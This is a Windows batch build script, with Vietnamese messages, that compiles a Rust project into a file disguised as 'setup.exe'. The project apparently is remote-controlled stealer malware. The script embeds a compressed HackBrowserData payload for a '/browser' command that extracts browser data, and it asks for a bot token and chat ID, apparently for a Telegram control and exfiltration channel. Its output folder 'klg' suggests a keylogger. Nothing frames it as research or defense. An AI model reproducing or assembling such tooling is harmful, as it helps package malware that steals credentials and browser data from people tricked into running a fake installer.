@echo off
title Dong Goi setup.exe (Rust)
echo ===================================================
echo   BUILD setup.exe TU BAN RUST (cargo)
echo ===================================================
echo.

cd /d "%~dp0"

where cargo >nul 2>nul
if errorlevel 1 (
    echo [ERR] Khong tim thay cargo. Cai Rust tai: https://rustup.rs
    pause
    exit /b
)

if not exist "hbd_payload.xz" (
    if exist "HackBrowserData\hack-browser-data.exe" (
        echo [*] Khong co hbd_payload.xz - build.rs se tu nen HackBrowserData\hack-browser-data.exe bang lzma-rs.
    ) else (
        echo [!] Khong co HackBrowserData\hack-browser-data.exe - lenh /browser se can file cuc bo.
    )
)

if not exist "src\config.rs" (
    if exist "src\config.example.rs" (
        echo [*] Khong co src\config.rs - sao chep tu src\config.example.rs.
        echo [!] Hay dien BOT_TOKEN / CHAT_ID / SECRET_KEY truoc khi dung!
        copy /Y "src\config.example.rs" "src\config.rs" >nul
    )
)

echo [*] Dang bien dich ban release ...
cargo build --release
if errorlevel 1 (
    echo.
    echo [ERR] Bien dich that bai! Xem thong tin loi phia tren.
    pause
    exit /b
)

copy /Y "target\release\setup.exe" ".\setup.exe" >nul

echo.
echo ===================================================
echo [OK] Bien dich thanh cong!
echo File dau ra: klg\setup.exe
echo ===================================================
pause
